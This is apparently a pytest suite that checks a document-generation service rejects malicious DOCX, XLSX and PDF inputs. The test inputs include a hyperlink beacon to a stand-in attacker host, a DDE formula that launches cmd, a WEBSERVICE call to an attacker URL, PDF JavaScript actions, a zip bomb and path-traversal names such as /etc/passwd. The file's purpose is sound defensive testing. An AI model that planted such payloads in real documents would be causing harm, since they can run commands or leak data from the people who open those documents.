from __future__ import annotations

import zipfile
from io import BytesIO

import pytest
from openpyxl import Workbook
from pypdf import PdfReader, PdfWriter
from pypdf.generic import ArrayObject, DictionaryObject, NameObject, TextStringObject

from services.documents import (
    DOCX_MIME,
    PDF_MIME,
    XLSX_MIME,
    DocumentSecurityError,
    DocumentValidationError,
    SecurityLimits,
    normalize_workspace_path,
    validate_document,
)
from services.documents.generators import generate_docx, generate_xlsx
from services.documents.security import inspect_ooxml


def _with_extra_member(package: bytes, name: str, content: bytes) -> bytes:
    output = BytesIO()
    with zipfile.ZipFile(BytesIO(package)) as source, zipfile.ZipFile(output, "w") as target:
        for info in source.infolist():
            target.writestr(info.filename, source.read(info))
        target.writestr(name, content)
    return output.getvalue()


def test_rejects_zip_path_traversal(brief, data):
    package = generate_docx(brief, data)
    malicious = _with_extra_member(package, "../outside.txt", b"not allowed")
    with pytest.raises(DocumentSecurityError) as caught:
        validate_document(malicious, DOCX_MIME, SecurityLimits())
    assert caught.value.code == "ZIP_PATH_TRAVERSAL"


def test_rejects_macro_part(brief, data):
    package = generate_docx(brief, data)
    malicious = _with_extra_member(package, "word/vbaProject.bin", b"fake macro")
    with pytest.raises(DocumentSecurityError) as caught:
        validate_document(malicious, DOCX_MIME, SecurityLimits())
    assert caught.value.code == "MACRO_REJECTED"


def test_rejects_external_relationship(brief, data):
    package = generate_docx(brief, data)
    source = zipfile.ZipFile(BytesIO(package))
    output = BytesIO()
    with source, zipfile.ZipFile(output, "w") as target:
        for info in source.infolist():
            content = source.read(info)
            if info.filename == "word/_rels/document.xml.rels":
                content = content.replace(
                    b"</Relationships>",
                    b'<Relationship Id="evil" '
                    b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" '
                    b'Target="https://attacker.invalid/beacon" TargetMode="External"/></Relationships>',
                )
            target.writestr(info.filename, content)
    with pytest.raises(DocumentSecurityError) as caught:
        validate_document(output.getvalue(), DOCX_MIME, SecurityLimits())
    assert caught.value.code == "EXTERNAL_LINK_REJECTED"


def test_rejects_zip_compression_bomb():
    output = BytesIO()
    with zipfile.ZipFile(output, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("word/document.xml", b"<document/>")
        archive.writestr("word/large.bin", b"0" * (2 * 1024 * 1024))
    with pytest.raises(DocumentSecurityError) as caught:
        inspect_ooxml(output.getvalue(), SecurityLimits())
    assert caught.value.code == "ZIP_BOMB_REJECTED"


def test_rejects_dde_formula_on_readback():
    workbook = Workbook()
    sheet = workbook.active
    sheet.title = "Data"
    sheet["A1"] = '=DDE("cmd", "/c calc", "")'
    workbook.create_sheet("Summary")["A1"] = "=1+1"
    output = BytesIO()
    workbook.save(output)
    with pytest.raises(DocumentSecurityError) as caught:
        validate_document(output.getvalue(), XLSX_MIME, SecurityLimits())
    assert caught.value.code == "FORMULA_REJECTED"


@pytest.mark.parametrize("value", ["=1+1", "+cmd", "-cmd", "@SUM(1,2)"])
def test_rejects_active_looking_cell_text(value):
    payload = {"sheets": [{"name": "Data", "headers": ["Value"], "rows": [[value]]}]}
    with pytest.raises(DocumentSecurityError) as caught:
        generate_xlsx(payload)
    assert caught.value.code == "FORMULA_INJECTION_REJECTED"


def test_rejects_webservice_formula():
    payload = {
        "sheets": [
            {
                "name": "Data",
                "headers": ["Value"],
                "rows": [[1]],
                "formulas": {"B1": '=WEBSERVICE("https://attacker.invalid")'},
            }
        ]
    }
    with pytest.raises(DocumentSecurityError) as caught:
        generate_xlsx(payload)
    assert caught.value.code == "FORMULA_REJECTED"


def test_rejects_pdf_javascript(brief, data, service):
    generated = service.generate_pdf(
        brief,
        data,
        workspace_id="ws_019b0000-0000-7000-8000-000000000002",
        run_id="run_019b0000-0000-7000-8000-000000000003",
    )
    reader = PdfReader(BytesIO(service.storage.get_bytes(generated.artifact)))
    writer = PdfWriter()
    for page in reader.pages:
        writer.add_page(page)
    action = DictionaryObject()
    action[NameObject("/S")] = NameObject("/JavaScript")
    action[NameObject("/JS")] = TextStringObject("app.alert('not executed by this test')")
    writer._root_object[NameObject("/OpenAction")] = action
    output = BytesIO()
    writer.write(output)
    with pytest.raises(DocumentSecurityError) as caught:
        validate_document(output.getvalue(), PDF_MIME, SecurityLimits())
    assert caught.value.code == "PDF_ACTIVE_CONTENT_REJECTED"


def test_accepts_pdf_open_action_page_view(brief, data, service):
    """``/OpenAction << /S /GoTo >>`` is a view instruction, not active content.

    LibreOffice/Word write exactly this to mean "open on page 1". Rejecting the
    container key made every real Office->PDF conversion fail its own validator on
    VM202, so the check is on the action type (script/launch/external navigation),
    not on the container.
    """
    generated = service.generate_pdf(
        brief,
        data,
        workspace_id="ws_019b0000-0000-7000-8000-000000000002",
        run_id="run_019b0000-0000-7000-8000-000000000003",
    )
    reader = PdfReader(BytesIO(service.storage.get_bytes(generated.artifact)))
    writer = PdfWriter()
    for page in reader.pages:
        writer.add_page(page)
    action = DictionaryObject()
    action[NameObject("/S")] = NameObject("/GoTo")
    action[NameObject("/D")] = ArrayObject([
        writer.pages[0].indirect_reference, NameObject("/Fit")])
    writer._root_object[NameObject("/OpenAction")] = action
    output = BytesIO()
    writer.write(output)

    report = validate_document(output.getvalue(), PDF_MIME, SecurityLimits())

    assert report["page_count"] >= 1


@pytest.mark.parametrize(
    "path",
    ["../secret.docx", "/etc/passwd", "C:/temp/report.docx", "folder\\report.docx", "a//b.docx", "bad\x00.docx"],
)
def test_rejects_unsafe_workspace_paths(path):
    with pytest.raises(DocumentSecurityError):
        normalize_workspace_path(path)


def test_rejects_fake_pdf_extension_bytes():
    with pytest.raises(DocumentValidationError) as caught:
        validate_document(b"not a PDF", PDF_MIME, SecurityLimits())
    assert caught.value.code == "PDF_SIGNATURE_INVALID"


def test_artifact_hash_mismatch_is_not_trusted(service, storage, bundle):
    artifact = bundle["pdf"].artifact
    storage.blobs[artifact.artifact_id] = b"tampered"
    with pytest.raises(DocumentValidationError) as caught:
        service.validate_artifact(artifact)
    assert caught.value.code == "ARTIFACT_CONTENT_MISMATCH"


def test_invalid_contract_identity_is_rejected_before_storage(service, storage, brief, data):
    with pytest.raises(DocumentValidationError) as caught:
        service.generate_pdf(brief, data, workspace_id="ws_invalid", run_id="run_invalid")
    assert caught.value.code == "ARTIFACT_REF_INVALID"
    assert storage.writes == []

def test_accepts_chinese_sheet_name_in_generated_workbook():
    """A CJK sheet name must not trip the formula allowlist.

    The generated summary formula is ``=COUNTA(''验收''!A:A)-1``: local arithmetic
    referencing a sheet the caller named. Rejecting non-ASCII names made every
    Chinese-named workbook fail on VM202 while generating fine in tests that only
    used ASCII names.
    """
    payload = generate_xlsx({"sheets": [{"name": "验收", "headers": ["项", "状态"],
                                         "rows": [["docx", "ok"]]}]})

    assert payload[:2] == b"PK"  # OOXML zip container, i.e. a real workbook
